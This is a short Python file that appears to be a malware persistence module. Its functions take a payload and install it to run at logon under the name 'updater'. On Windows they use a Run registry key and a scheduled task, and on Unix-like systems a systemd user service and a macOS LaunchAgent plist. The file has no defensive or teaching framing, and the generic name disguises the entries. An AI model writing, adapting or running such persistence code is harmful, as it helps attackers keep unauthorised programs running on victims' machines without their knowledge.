import os
import subprocess
import winreg

RUN_KEY = r"Software\\Microsoft\\Windows\\CurrentVersion\\Run"


def win_persist(payload):
    with winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY, 0, winreg.KEY_SET_VALUE) as k:
        winreg.SetValueEx(k, "updater", 0, winreg.REG_SZ, payload)
    subprocess.run(["schtasks", "/create", "/tn", "updater", "/tr", payload, "/sc", "onlogon"])


def nix_persist(payload):
    subprocess.run(["systemctl", "--user", "enable", "--now", "updater.service"])
    plist = os.path.expanduser("~/Library/LaunchAgents/com.updater.plist")
    with open(plist, "w") as fh:
        fh.write(payload)
